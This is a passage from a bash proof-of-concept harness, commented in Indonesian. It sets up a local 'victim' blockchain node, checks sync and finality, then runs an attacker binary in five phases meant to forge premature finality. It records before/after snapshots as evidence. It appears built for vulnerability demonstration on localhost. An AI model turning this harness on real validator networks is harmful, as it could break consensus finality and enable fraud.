    || { echo "FATAL: build docker victim gagal — lihat $OUT/victim-build.log"; exit 1; }
  docker rm -f "$VICTIM_CTR" >/dev/null 2>&1
  docker run -d --name "$VICTIM_CTR" --network host \
    -v "$GENESIS_JSON":/genesis.json:ro \
    -e RUST_LOG="$RUST_LOG_VAL" \
    "$VICTIM_IMAGE" node \
      --chain /genesis.json --datadir /data \
      --port 30403 --discovery.port 30404 --nat none \
      --http --http.addr 0.0.0.0 --http.port "$VICTIM_RPC_PORT" \
      --http.api eth,net,web3,admin \
      "${TRUSTED[@]}" >/dev/null \
    || { echo "FATAL: run victim gagal — docker logs $VICTIM_CTR"; exit 1; }
fi

# ---------------------------------------------------------------- [5/9] sync checkpoint
# ---- [4b/9] genesis hash fast-fail ----
GH1=""
for i in $(seq 1 30); do
  GH1=$(rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["0x0",false],"id":1}' "$VICTIM_RPC" | jq -r '.result.hash // empty')
  [ -n "$GH1" ] && break; sleep 2
done
GH2=$(rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["0x0",false],"id":1}' "http://127.0.0.1:8545" | jq -r '.result.hash // empty')
if [ -n "$GH1" ] && [ -n "$GH2" ] && [ "$GH1" != "$GH2" ]; then
  echo "FATAL: genesis mismatch victim=$GH1 miner=$GH2 — genesis berubah tanpa reset."
  echo "  Fix: ./poc.sh clean && pkill -af 'node-deploy/.local/node'; CLUSTER_RESET=1 ./poc.sh"
  exit 1
fi
echo "    genesis hash match: $GH1"
echo "[5/9] CHECKPOINT: tunggu victim sinkron dari validator cluster..."
V=0
for i in $(seq 1 240); do
  V=$(jnum "$VICTIM_RPC" latest)
  [ "$V" -ge 3 ] 2>/dev/null && break
  if [ -n "$VICTIM_PID" ] && ! kill -0 "$VICTIM_PID" 2>/dev/null; then
    echo "FATAL: proses victim mati — tail $OUT/victim.log:"; tail -20 "$OUT/victim.log"; exit 1
  fi
  sleep 2
done
[ "$V" -ge 3 ] 2>/dev/null || {
  echo "FATAL: victim tidak sinkron (blok=$V)."
  echo "--- victim log:"
  if [ -n "$VICTIM_PID" ] && [ -f "$OUT/victim.log" ]; then tail -40 "$OUT/victim.log"
  else docker logs "$VICTIM_CTR" 2>&1 | tail -40; fi
  echo "--- net_peerCount:"
  rpc_raw '{"jsonrpc":"2.0","method":"net_peerCount","params":[],"id":1}' "$VICTIM_RPC"; echo
  echo "--- genesis hash victim vs miner(8545):"
  rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["0x0",false],"id":1}' "$VICTIM_RPC" | jq -r '.result.hash // "null"'
  rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["0x0",false],"id":1}' "http://127.0.0.1:8545" | jq -r '.result.hash // "null"'
  exit 1
}
echo "    victim di blok $V"

# ---------------------------------------------------------------- [6/9] CHECKPOINT-1: finality organik
echo "[6/9] CHECKPOINT-1: verifikasi finality organik bergerak (normal flow)..."
F_PRE=$(jnum "$VICTIM_RPC" finalized)
F_POST=$F_PRE
for i in $(seq 1 300); do
  F_POST=$(jnum "$VICTIM_RPC" finalized)
  [ "$F_POST" -gt "$F_PRE" ] 2>/dev/null && break
  sleep 1
done
echo "{\"phase\":\"checkpoint1\",\"finalized_before\":$F_PRE,\"finalized_after\":$F_POST,\"validators\":$N,\"quorum\":$QUORUM,\"genesis\":\"$GENESIS_JSON\"}" | tee "$OUT/checkpoint1.json"
if [ "$F_POST" -gt "$F_PRE" ] 2>/dev/null; then
  echo "    CHECKPOINT-1 OK (finalized $F_PRE -> $F_POST)"
else
  echo "    !! CHECKPOINT-1 GAGAL dalam 300s — window mungkin tertutup (keterbatasan setup). Run tetap dilanjutkan untuk transkrip jujur."
fi

# ---------------------------------------------------------------- [7/9] BEFORE
echo "[7/9] BEFORE snapshot:"
for i in 1 2 3; do
  rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC" | tee -a "$OUT/before-finalized.jsonl"; echo
  sleep 2
done

# ---------------------------------------------------------------- [8/9] ATTACKER (5 fase)
echo "[8/9] Jalankan ATTACKER (OBSERVE -> CONTROL -> ATTACK -> PERSIST -> FORENSIC)..."
VICTIM_RPC="$VICTIM_RPC" \
ADVERTISE_IP=127.0.0.1 \
LISTEN_PORT="$ATTACK_PORT" \
QUORUM="$QUORUM" \
OBSERVE_HEADS="${OBSERVE_HEADS:-6}" \
CONTROL_HEADS="${CONTROL_HEADS:-3}" \
ATTACK_HEADS="${ATTACK_HEADS:-6}" \
PERSIST_HEADS="${PERSIST_HEADS:-8}" \
"$ATTACKER_BIN" 2>&1 | tee "$OUT/attack-transcript.log"
ARC=${PIPESTATUS[0]}

# ---------------------------------------------------------------- [9/9] AFTER + summary
echo "[9/9] AFTER snapshot:"
rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC" | tee "$OUT/after-finalized.jsonl"; echo
if [ -n "$VICTIM_PID" ]; then
  cp "$OUT/victim.log" "$OUT/victim-final.log"
else
  docker logs "$VICTIM_CTR" > "$OUT/victim-final.log" 2>&1
fi

echo "===================================================================="
if [ "${ARC:-3}" = "0" ]; then
  echo "HASIL: PREMATURE FINALITY TERFORGE (exit=0)."
  echo "Bukti  : $OUT/attack-transcript.log — FASE 3 'PREMATURE FINALITY FORGED' + FASE 5 retransmisi."
elif [ "${ARC:-3}" = "3" ]; then
  echo "HASIL: forge tidak teramati (exit=3). Diagnosa urut:"
  echo "  1) $OUT/checkpoint1.json — jika FAIL: window finality tidak pernah terbuka (setup)."
  echo "  2) grep 'insert first vote into local pool' $OUT/victim-final.log — jika kosong: vote tidak mencapai put_vote (session/enode)."
  echo "  3) grep 'Succeed to update fork choice' $OUT/victim-final.log — jalur import-path aktif?"
else
  echo "HASIL: attacker exit=${ARC:-3} (anomali) — baca $OUT/attack-transcript.log"
fi
echo "Artefak : $OUT/"
echo "Teardown: ./poc.sh clean"
echo "===================================================================="
exit "${ARC:-3}"
